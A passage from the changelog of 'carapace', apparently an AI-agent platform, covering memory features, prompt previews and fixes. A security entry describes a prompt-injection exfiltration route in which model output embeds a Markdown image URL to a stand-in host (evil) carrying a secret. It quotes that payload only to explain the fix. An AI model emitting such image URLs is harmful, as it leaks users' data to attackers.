  Two dismiss requests for one loop could both pass the existence check, and the losing insert's primary-key conflict surfaced as a 500. INSERT ... ON CONFLICT DO NOTHING makes the dismissal idempotent without a race window.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🐛 fix: show the current week on the home page and guard last week's digest
  ([`6f33d22`](https://github.com/thiesgerken/carapace/commit/6f33d220be0744ee91f7d285c3819cbed2de9061))

- 🐛 fix: show the current week on the home page and guard last week's digest
  ([`523fb49`](https://github.com/thiesgerken/carapace/commit/523fb4915f14040c3795c9268d24bd43e1ef5689))

  "This week" now shows the current week's sessions and falls back to last week's digest only while the week has none yet. The digest is skipped while it covers a session that turned private or was deleted, since it stays current until the sweep purges that session.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

## v0.161.0 (2026-10-11)


### Other


- Merge pull request #375 from thiesgerken/feat/memory-in-prompt
  ([`a56292a`](https://github.com/thiesgerken/carapace/commit/a56292a500d6b5b83ae25cc266d49ad336a18388))

- Merge pull request #383 from thiesgerken/settings/memory-section-layout
  ([`f2f08a9`](https://github.com/thiesgerken/carapace/commit/f2f08a9d45c2135517ebf71b764fd91dd30efa99))

- Merge pull request #380 from thiesgerken/settings/prompt-preview-highlight
  ([`6772c60`](https://github.com/thiesgerken/carapace/commit/6772c60fd4c1039401c91865603f106d6a0d61dd))

- Merge pull request #379 from thiesgerken/memory/job-memory-context
  ([`874ede7`](https://github.com/thiesgerken/carapace/commit/874ede7581a7828c6134ab38cb4fbfa528b6ab22))

- Merge pull request #377 from thiesgerken/settings/prompt-preview
  ([`14118cb`](https://github.com/thiesgerken/carapace/commit/14118cb9297efdf5fb86768e284fd2b2df95ca6b))

- Merge branch 'feat/memory-in-prompt' into settings/prompt-preview
  ([`b121085`](https://github.com/thiesgerken/carapace/commit/b12108530314894dcdbc311ca0e6c238344bd078))

- Merge pull request #378 from thiesgerken/memory/prompt-preview
  ([`7e44518`](https://github.com/thiesgerken/carapace/commit/7e445183b5ebb5b3f3776a09087375390375461a))

- Merge pull request #376 from thiesgerken/memory/prompt-block
  ([`be36726`](https://github.com/thiesgerken/carapace/commit/be36726fc11280a116c4001ae36d3fae2d43565b))

- 🎉 init: integration branch for memory in the agent prompt
  ([`a5984a2`](https://github.com/thiesgerken/carapace/commit/a5984a2fc15a26c6ed9a3a9439518496b9daa153))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NkHyCyWAAKp79dDUaVrZmY

### ✨ Features


- ✨ feat: memory in the agent's system prompt, with prompt preview
  ([`a56292a`](https://github.com/thiesgerken/carapace/commit/a56292a500d6b5b83ae25cc266d49ad336a18388))

- ✨ feat: highlighted tool definitions and Markdown rendering in the prompt preview
  ([`6772c60`](https://github.com/thiesgerken/carapace/commit/6772c60fd4c1039401c91865603f106d6a0d61dd))

- ✨ feat: token share bar for the prompt preview's sections
  ([`dae8361`](https://github.com/thiesgerken/carapace/commit/dae83618778df34b36af5fe19df62f0045cd610c))

  A stacked bar above the sections sizes each segment by its token share, in the chat context gauge's palette, with the cache boundary as a tick. Hovering or focusing a segment names it with tokens and share; clicking opens its section and scrolls to it. Section headers carry a matching colour dot. The memory section stays raw text in the rendered view too, so Markdown images in distilled, untrusted content are never fetched.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat: highlight tool definitions and render prompt sections as Markdown
  ([`9e33e72`](https://github.com/thiesgerken/carapace/commit/9e33e729b55a284a900f0a7d5df9edffe8806f23))

  The System prompts page highlights the tool definitions as JSON with the chat's Shiki setup and renders the other sections with the chat's Markdown renderer, with a Rendered / Raw toggle to see the exact text. Section bodies mount on first open, so Shiki only runs for sections someone looks at. The agent's memory section is titled just "Memory".

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat: per-job memory_context flag for the memory block
  ([`874ede7`](https://github.com/thiesgerken/carapace/commit/874ede7581a7828c6134ab38cb4fbfa528b6ab22))

- ✨ feat: per-job memory_context flag for the memory block
  ([`afd2f0c`](https://github.com/thiesgerken/carapace/commit/afd2f0c7665aa4e3999a48f46eac27c75e97207f))

  Job sessions get the memory block only when their job sets memory_context (default off); other unattended sessions never get it. Independent of memory_enabled, so a job reading memory is not extracted back into it by default. The job editor gets the toggle.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: memory prompt budget setting and system prompt preview page
  ([`14118cb`](https://github.com/thiesgerken/carapace/commit/14118cb9297efdf5fb86768e284fd2b2df95ca6b))

- ✨ feat: prompt preview endpoint for every LLM role
  ([`7e44518`](https://github.com/thiesgerken/carapace/commit/7e445183b5ebb5b3f3776a09087375390375461a))

- ✨ feat: prompt preview endpoint for every LLM role
  ([`376b2a8`](https://github.com/thiesgerken/carapace/commit/376b2a8ca38567c76c4443e74b68284a6593ad42))

  GET /api/prompts/preview?role=... runs each role's real agent (built by the same function its real calls use) against a model that only records the first request, and returns the tool definitions plus the prompt's assembly sections with token counts, the cacheable prefix and, for the agent, the memory budget usage. Sections that no longer add up to the recorded instructions fail with PromptDriftError.

  The agent's fixed instructions, the sentinel's instructions and policy loader, and the titler, compaction and memory agent constructors move into named functions so the preview reuses them.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: memory block in the main agent's system prompt
  ([`be36726`](https://github.com/thiesgerken/carapace/commit/be36726fc11280a116c4001ae36d3fae2d43565b))

- ✨ feat: memory block in the main agent's system prompt
  ([`55b1f5a`](https://github.com/thiesgerken/carapace/commit/55b1f5ad77b5cdd629a3aa0e5d2d983f580944d5))

  A deterministic, budgeted block of the newest memory records: the current week's sessions, week digests for the rest of the month, month digests before, each period falling back a level without a digest. Rendered oldest first and marked as data. Frozen per session in the session state and only refreshed by compaction, so it never breaks the cached conversation. Budget is a user setting with a platform default.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: memory prompt budget setting and a system prompt preview page
  ([`5d04acc`](https://github.com/thiesgerken/carapace/commit/5d04accfc4e14f35a0d44f55578aa1c7c852fde1))

  Adds the memory prompt budget to the account's memory settings (empty uses the platform default, 0 turns it off) and a Settings → System prompts page that shows each role's simulated prompt section by section with token counts, the cacheable prefix boundary and, for the agent, memory budget usage. Built against the preview contract from #375.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

### 💄 UI/UX


- 💄 style: group the memory settings section
  ([`f2f08a9`](https://github.com/thiesgerken/carapace/commit/f2f08a9d45c2135517ebf71b764fd91dd30efa99))

- 💄 style: group the memory settings into budget, models and agent prompt
  ([`40f8499`](https://github.com/thiesgerken/carapace/commit/40f8499a14e0940695e4e39117c5df495fccd0f2))

  Auto mode and time zone share the first row; the four limits, the two memory models and the agent prompt budget each get a labelled group with an even grid. The System prompts link sits next to the budget field as a secondary button, and long hints moved into help tooltips.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 style: label the agent's memory stat just "Memory"
  ([`06fa952`](https://github.com/thiesgerken/carapace/commit/06fa95252d22f05fb6ef93480619e903171daf4e))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

### 🐛 Bug Fixes


- 🐛 fix: gate the job memory block on the job channel
  ([`daf16c1`](https://github.com/thiesgerken/carapace/commit/daf16c17d064bc1fc40ec104f0f4d62c7d02e496))

  A persistent session a job runs in is the user's chat and keeps latest_job_run forever, so gating on it would strip that chat's block after every compaction. Job sessions are now recognized by channel, like extraction eligibility.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

## v0.160.3 (2026-10-11)


### Other


- Merge pull request #382 from thiesgerken/fix/img-src-csp
  ([`94b9b9c`](https://github.com/thiesgerken/carapace/commit/94b9b9c58657cb88e7b1b7ebee1f13ba04bb981f))

### 🔒 Security


- 🔒️ feat: restrict image sources with a Content-Security-Policy
  ([`94b9b9c`](https://github.com/thiesgerken/carapace/commit/94b9b9c58657cb88e7b1b7ebee1f13ba04bb981f))

- 🔒️ feat: restrict image sources with a Content-Security-Policy
  ([`0dc2916`](https://github.com/thiesgerken/carapace/commit/0dc29169ec23b3138efa787cfcacd672bbe87247))

  The frontend's nginx now sends `img-src 'self' data: blob:` plus extra origins from CARAPACE_CSP_IMG_SRC_EXTRA, rendered from a template at container start so one image serves every deployment. Helm exposes it as frontend.csp.imgSrcExtra, Docker Compose passes the env through.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

## v0.160.2 (2026-10-11)


### Other


- Merge pull request #381 from thiesgerken/fix/markdown-remote-images
  ([`ba1fe6d`](https://github.com/thiesgerken/carapace/commit/ba1fe6d3382063cf4418e5dab6719f59c66e0b88))

### 🔒 Security


- 🔒️ fix: never load remote images from rendered Markdown
  ([`ba1fe6d`](https://github.com/thiesgerken/carapace/commit/ba1fe6d3382063cf4418e5dab6719f59c66e0b88))

- 🔒️ fix: never load remote images from rendered Markdown
  ([`24faa86`](https://github.com/thiesgerken/carapace/commit/24faa862fd4fdb5d34a090fd03ffaa1c3205f97a))

  Injected model output could exfiltrate data through image URLs (![](https://evil/?q=<secret>)), fetched by the browser without a click. Markdown images now load only from our own origin; anything else renders as a link showing its URL. Remote SVG <image>s (mermaid's image shape) are dropped from rendered diagrams.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

### 🐛 Bug Fixes


- 🐛 fix: strip remote SVG images from HTML-serialized mermaid output
  ([`af3ec5f`](https://github.com/thiesgerken/carapace/commit/af3ec5f067f2c0ce62c3ba79e3aea12cf1e5b1bd))

  Mermaid's strict mode returns DOMPurify's HTML serialization, which the XML parser rejected (e.g. on <br>), so the stripper found no images and passed the remote <image> through. Parse with the HTML parser instead.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

## v0.160.1 (2026-10-11)


### Other


- Merge pull request #374 from thiesgerken/memory/month-digest-cap
  ([`6b2b489`](https://github.com/thiesgerken/carapace/commit/6b2b48955a4d63152ccfd9c2152f1a0c982337d5))

### 🐛 Bug Fixes


- 🐛 fix: raise the digest output caps
  ([`6b2b489`](https://github.com/thiesgerken/carapace/commit/6b2b48955a4d63152ccfd9c2152f1a0c982337d5))

- 🐛 fix: raise the week digest output cap to 20,000
  ([`d173d96`](https://github.com/thiesgerken/carapace/commit/d173d9668ff9586bc6d8c817982e27c5749a2516))

  6,000 is not enough for week digests either once reasoning tokens count against the cap.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 fix: give month digests their own output cap
  ([`37cf001`](https://github.com/thiesgerken/carapace/commit/37cf001b5666c4048a425333bcc49d851552b47b))

  Month digests share no cap with week digests anymore: 50,000 output tokens instead of 6,000, which a month digest exceeded in prod. Reasoning tokens count towards max_tokens on OpenAI/Codex and on Anthropic with thinking, which the comments now say.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

## v0.160.0 (2026-10-11)


### Other


- Merge pull request #373 from thiesgerken/memory/chat-sidebar-extraction
  ([`2ac0088`](https://github.com/thiesgerken/carapace/commit/2ac0088dc26db72b44ab8a04a369635890429352))

### ✨ Features


- ✨ feat: show the session's memory in the chat inspector
  ([`2ac0088`](https://github.com/thiesgerken/carapace/commit/2ac0088dc26db72b44ab8a04a369635890429352))

- ✨ feat: show the session's memory in the chat inspector
  ([`6106f0b`](https://github.com/thiesgerken/carapace/commit/6106f0be3af3533ca32178ca57a21ca214a2aaec))

  A collapsible Memory card in the chat inspector (desktop column and the mobile Details sheet) shows the extraction state, an unfinished task, the abstract, facts by category with links to their events, and a link to the session in the Memory tab. The header chip opens and scrolls to it, which replaces the extraction drawer (removed in the previous commit).

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat: show the session's memory in the chat inspector
  ([`18324b2`](https://github.com/thiesgerken/carapace/commit/18324b230292dd1422236d739a44bf406a7948c2))

  A collapsible Memory card in the chat inspector (desktop column and the mobile Details sheet) shows the extraction state, an unfinished task, the abstract, facts by category with links to their events, and a link to the session in the Memory tab. The header chip opens and scrolls to it, which replaces the extraction drawer.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

## v0.159.2 (2026-10-11)


### Other


- Merge pull request #372 from thiesgerken/fix/settings-anchor-scroll
  ([`750b6c8`](https://github.com/thiesgerken/carapace/commit/750b6c8f4598699f61575f12c852377c482d1fb1))

### 🐛 Bug Fixes


- 🐛 fix: keep the app shell in place on hash links
  ([`750b6c8`](https://github.com/thiesgerken/carapace/commit/750b6c8f4598699f61575f12c852377c482d1fb1))

- 🐛 fix: let the embedded users section shrink below its content
  ([`b0e6b1b`](https://github.com/thiesgerken/carapace/commit/b0e6b1b5ad7db20d8ffbaa6423d569e8dd509fa3))

  overflow:clip, unlike hidden, does not reset a flex item's min-height:auto, so in the settings column the section grew to its content height and the inner panes stopped scrolling.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix: keep the app shell in place on hash links
  ([`b557bbd`](https://github.com/thiesgerken/carapace/commit/b557bbdff202499a5ecd891ee7d4555934a38203))

  The shell and page frames used overflow:hidden, which still makes them scroll containers. A hash jump or scrollIntoView (e.g. a direct load of /settings/account#memory) scrolled them whenever anything overflowed, pushing the header out of view and leaving a blank strip at the bottom. overflow:clip cannot be scrolled, so only the inner panes move.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

## v0.159.1 (2026-10-11)


### Other


- Merge pull request #371 from thiesgerken/memory/untimestamped-events
  ([`d38095c`](https://github.com/thiesgerken/carapace/commit/d38095c112ce355aa5b20847f487e237616bae3e))

### 🐛 Bug Fixes


- 🐛 fix: memory spawn for sessions whose events carry no timestamp
  ([`d38095c`](https://github.com/thiesgerken/carapace/commit/d38095c112ce355aa5b20847f487e237616bae3e))

- 🐛 fix: date memory sessions whose events carry no timestamp
  ([`0d44bd1`](https://github.com/thiesgerken/carapace/commit/0d44bd11ad3a54f1d9bc484ebdb48a27b2382abc))

  Sessions stored before events were stamped on write have events without a timestamp key, so first_user_message_at raised KeyError and every such session failed to spawn ("cannot prepare transcript: KeyError: 'timestamp"). The session's created_at now stands in, passed explicitly by the spawner, the manual spawn and the extraction handler.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

## v0.159.0 (2026-10-11)


### ✨ Features


- ✨Merge pull request #310 from thiesgerken/feat/long-term-memory
  ([`2eb56d2`](https://github.com/thiesgerken/carapace/commit/2eb56d2b0966202fc27a99c3b35bfb9c16169343))

- ✨ feat: long-term memory (integration)
  ([`2eb56d2`](https://github.com/thiesgerken/carapace/commit/2eb56d2b0966202fc27a99c3b35bfb9c16169343))

- ✨ feat: per-category fact files in the memory mirror
  ([`72ce86c`](https://github.com/thiesgerken/carapace/commit/72ce86cb8c53f88576698f637a7672de8a2b6cd9))

- ✨ feat: add failed digest sources with "Add N dependencies"
  ([`64dd1fd`](https://github.com/thiesgerken/carapace/commit/64dd1fdbdbede7bc9b5223727282bdfd189dbcc6))

  A run covers pending and failed tasks, so include_dependencies now adds failed source tasks without a current record too, alongside the pending ones. A digest no longer stays short of a failed extraction after the user added its dependencies.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: per-category fact files in the memory mirror
  ([`77000f2`](https://github.com/thiesgerken/carapace/commit/77000f21f2132c52c53c1f83ae3ebba1c74db9f5))

  The mirror now also writes memory/facts/<category>.md: all facts of the current extractions in that category, newest session first, each linked to its session file. Render-only, no new state.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ✨ feat: timeline as a month calendar
  ([`03ea82d`](https://github.com/thiesgerken/carapace/commit/03ea82d99212b2d36b084927c292d5bcb38ff6ed))

- ✨ feat: refresh all outdated memory records with one button
  ([`3a55c66`](https://github.com/thiesgerken/carapace/commit/3a55c66bf64c74e65de3b0689ccae4cdfa8432c9))

  POST /memory/tasks/spawn-outdated spawns a pending manual task with an estimate for every outdated session extraction, week digest and month digest that has no open task, and returns the counts per kind. The status reports the same counts, and the status strip shows a "Refresh N outdated records" button with an inline confirmation. The sweep still never respawns outdated records.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: timeline as a month calendar
  ([`7748398`](https://github.com/thiesgerken/carapace/commit/774839872423960ddecf8e9dc8af5a3c659d7fb5))

  Rows are the month's ISO weeks (Thursday rule), the week column carries the week digest's coverage, badge and open task, day cells count the week's sessions per day, and a month digest row sits above. Arrows and a month select move between months with data.

  GET /memory/periods week nodes gain `days` (sessions per day, Monday first), placed by session creation date and clamped into the week.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat: memory prompts lead with SOUL.md and USER.md
  ([`a9b35b7`](https://github.com/thiesgerken/carapace/commit/a9b35b7371fd637741a1eaf1005b08839254de87))

  Extraction and digest system prompts start with the user's SOUL.md and USER.md, so the model writes as the user's agent and uses their name. A new shared rule keeps both files context only: facts and digest content come from the material alone. The files stay out of the prompt version, and their tokens count towards estimates.

  The agent's workspace layout lists the read-only memory/ mirror.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): show digest dependencies in the task list and run dialog
  ([`8c1aa03`](https://github.com/thiesgerken/carapace/commit/8c1aa03e27e8c79caab90ef90ab584f81617b648))

  A digest's status cell says "waiting for N extractions" while it is blocked on its sources, or "N extractions missing" when sources are pending, failed or cancelled; clicking it filters the list to the period's source tasks.

  The run dialog warns when selected digests have pending sources outside the selection and offers "Add N dependencies". The selection carries include_dependencies, so this works for filter selections too, and the estimate response reports missing_dependencies.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: sort memory tasks by last activity or period
  ([`4ec4acf`](https://github.com/thiesgerken/carapace/commit/4ec4acf3573c6b68bdd0e2a162094b0a43ed3a95))

- ✨ feat: sort memory tasks by last activity or period
  ([`0e21e60`](https://github.com/thiesgerken/carapace/commit/0e21e608f358878e760d39c21ffdb48d8879b3cf))

  The Tasks table was always ordered by target period, so recent work was hard to find. GET /api/memory/tasks takes sort=activity (default, last change first) or sort=period. The table shows a "Last activity" column, and the Target and Last activity headers set the sort.

  The Model column now shows the model a task ran with or would run with now (provenance, override, current role default), not the spawn-time estimate model, and the model filter options follow the same rule. A retry clears started_at, so a retried task's activity is its re-queue, not its old start.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ✨ feat(memory): digests wait for their queued and running sources
  ([`eff6018`](https://github.com/thiesgerken/carapace/commit/eff601854d6cfc74ff81754e239121c025da6420))

  A queued digest whose period still has queued or running source tasks (session extractions for a week; session extractions and week digests for a month) is no longer claimed. It stays queued with blocked_reason=dependencies until they finish. Pending sources do not block, since nobody runs them.

  Task views of digests carry a dependency summary (waiting, pending ids, failed), computed for a whole list page in one query.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

### Other


- Merge pull request #370 from thiesgerken/memory/facts-mirror
  ([`72ce86c`](https://github.com/thiesgerken/carapace/commit/72ce86cb8c53f88576698f637a7672de8a2b6cd9))

- Merge branch 'feat/long-term-memory' into memory/facts-mirror
  ([`32ca8fb`](https://github.com/thiesgerken/carapace/commit/32ca8fbf773bd43225012485f5cbcbb50ace766a))

- Merge pull request #369 from thiesgerken/memory/run-failed
  ([`6e36c5d`](https://github.com/thiesgerken/carapace/commit/6e36c5d06b71e095c02703e5c7adc1284f782520))

  [Funes (Dev)] Run failed memory tasks from a selection

- 💬 copy: keep free mirrors apart from tasks that fail again
  ([`57c94e6`](https://github.com/thiesgerken/carapace/commit/57c94e6bda23909833572559b18c50d8f71b084f))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- Merge pull request #368 from thiesgerken/memory/anthropic-only-cache
  ([`1057ab6`](https://github.com/thiesgerken/carapace/commit/1057ab68acf90140d08f962e3e1581f2e0baea44))

- Merge pull request #367 from thiesgerken/memory/filter-active-default
  ([`a1caae8`](https://github.com/thiesgerken/carapace/commit/a1caae803d2adb6a7f7df70bdb536eac6567ba6f))

- Merge pull request #366 from thiesgerken/memory/filter-bar
  ([`f2473f9`](https://github.com/thiesgerken/carapace/commit/f2473f93f67e4ab0058743b40de3e029999ef992))

- Merge branch 'feat/long-term-memory' into memory/filter-bar
  ([`cb2ed68`](https://github.com/thiesgerken/carapace/commit/cb2ed68f9d198f88bf66ac699da78a2c45a75ac0))

- Merge pull request #365 from thiesgerken/memory/timeline-calendar
  ([`03ea82d`](https://github.com/thiesgerken/carapace/commit/03ea82d99212b2d36b084927c292d5bcb38ff6ed))

- Merge pull request #364 from thiesgerken/memory/respawn-outdated
  ([`85db9b6`](https://github.com/thiesgerken/carapace/commit/85db9b62ada9d96b81565e55de0cc11cc7beb2aa))

  [Funes (Dev)] Refresh all outdated memory records with one button

- 📝 docs: outdated refresh reports skipped records
  ([`bba15de`](https://github.com/thiesgerken/carapace/commit/bba15deb62017a6490962d15e0ccca8ab5affa22))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🥅 fix: report records the outdated refresh could not spawn
  ([`de90c63`](https://github.com/thiesgerken/carapace/commit/de90c6340b0dbde15b7c8f9ef7afb437d4566786))

  A record that keeps failing eligibility or estimation stays outdated, so the button keeps counting it. The response now carries the skipped targets with their reasons, and the notice names them.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- Merge pull request #363 from thiesgerken/memory/anthropic-prompt-cache
  ([`eb64123`](https://github.com/thiesgerken/carapace/commit/eb641231ae98d9d496baeac2381ed6e25977da00))

- Merge pull request #360 from thiesgerken/memory/shared-prompt-prefix
  ([`dba601f`](https://github.com/thiesgerken/carapace/commit/dba601f3191fd2c474901fc784a9b178709c9983))

- 📝 docs: caching depends on the provider, Anthropic breakpoints aren't set
  ([`a38140d`](https://github.com/thiesgerken/carapace/commit/a38140d037726ddd08cf527a18d7a58b85a420d3))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/shared-prompt-prefix
  ([`b251f11`](https://github.com/thiesgerken/carapace/commit/b251f11c0b106129a6fe7eb43cdfd413481b78a7))

- Merge pull request #361 from thiesgerken/memory/soul-user-context
  ([`d559a96`](https://github.com/thiesgerken/carapace/commit/d559a96ddb587f8fae06b5916c94e182fa52c59f))

  [Funes (Dev)] Memory prompts lead with SOUL.md and USER.md

- 💬 prompt: label each shared prefix file with its name
  ([`d54b2c7`](https://github.com/thiesgerken/carapace/commit/d54b2c71c328cfabbdc183c8e0f227fedcb539b7))

  Role instructions refer to SOUL.md and USER.md by name; the files' own headings are user-written, so the prefix puts a `# <file name>` heading on each.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge pull request #358 from thiesgerken/memory/week-labels
  ([`8f98047`](https://github.com/thiesgerken/carapace/commit/8f980477c084a3e106e367a68a989f9d06e537aa))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/week-labels
  ([`4241f12`](https://github.com/thiesgerken/carapace/commit/4241f12de83c4649b331da086dc900e91f8704e8))

- Merge pull request #356 from thiesgerken/memory/seed-memory-models
  ([`8311715`](https://github.com/thiesgerken/carapace/commit/8311715bc9419a06fe659901ebd9429089288235))

  🗃️ Seed memory models from the agent and sentinel tiers

- 🗃️ migration: strip the memory user settings on downgrade below 0006
  ([`6b37c5d`](https://github.com/thiesgerken/carapace/commit/6b37c5d18e9638d68446053e128e31a29dfae17d))

  The pre-memory UserConfig forbids unknown keys and every post-0006 config is a full dump, so a downgrade drops timezone, memory and the memory default models from each user.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🗃️ migration: seed the memory models from the agent and sentinel tiers
  ([`a95e3c8`](https://github.com/thiesgerken/carapace/commit/a95e3c89db7b4915d08d0c9bd20ba287ef852ffc))

  0006 copies sentinel → memory_low and agent → memory_high, for the platform 'agent' row and each user's default_models, only where the target is unset and the source is set. The platform row only exists once an admin saved platform settings, so the runtime fallback for memory_low becomes the sentinel model too and fresh installs get the same mapping.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge pull request #357 from thiesgerken/memory/tasks-unfinished-filter
  ([`46b832a`](https://github.com/thiesgerken/carapace/commit/46b832a13cbca99bc257d101d9b06488935c4b5e))

- 📝 docs: tasks tab opens on the Unfinished status filter
  ([`0cccf91`](https://github.com/thiesgerken/carapace/commit/0cccf91c2ad649ce2f9f56612a53e1ef2e0ddd2d))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge pull request #355 from thiesgerken/memory/task-detail-dependencies
  ([`365a017`](https://github.com/thiesgerken/carapace/commit/365a0176fd97df05294a51fe1fd8810afe990eb6))

- Merge pull request #354 from thiesgerken/memory/digest-dependencies-ui
  ([`6e4553d`](https://github.com/thiesgerken/carapace/commit/6e4553de8950fe1255aea393eae1edb68ab45257))

  [Funes (Dev)] ✨ Memory: digest dependencies in the task list and run dialog

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/digest-dependencies-ui
  ([`09becc2`](https://github.com/thiesgerken/carapace/commit/09becc220a2c667d128c19b86ec32d8ba8b2676f))

  # Conflicts: #	frontend/messages/de.json #	frontend/messages/en.json #	frontend/src/components/memory-tasks-view.tsx

- Merge pull request #353 from thiesgerken/memory/tasks-tab-bundle
  ([`ee98824`](https://github.com/thiesgerken/carapace/commit/ee9882473b36877ca26f7ded31d382a3b903ab94))

- ✅ test: task fixture carries #351's dependencies field
  ([`afb1c53`](https://github.com/thiesgerken/carapace/commit/afb1c5323d6a4dc23528602c10cc0d727b9bc124))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge branch 'feat/long-term-memory' into memory/tasks-tab-bundle
  ([`381f5bc`](https://github.com/thiesgerken/carapace/commit/381f5bc0503f5a8f83b6f300d64063218294dfe1))

- Merge pull request #351 from thiesgerken/memory/digest-dependencies
  ([`dab1838`](https://github.com/thiesgerken/carapace/commit/dab183878229dba48a96e79f36d6d513ad648b97))

  [Funes (Dev)] ✨ Memory: digests wait for their running extractions

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/tasks-tab-bundle
  ([`1d2e165`](https://github.com/thiesgerken/carapace/commit/1d2e16595e9c64b440f3acbfef8e707f4e2800b1))

- ✅ test: a done task's expansion shows the record it produced
  ([`addc0be`](https://github.com/thiesgerken/carapace/commit/addc0beff06a043924d1b9969567c2e10aa9191d))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

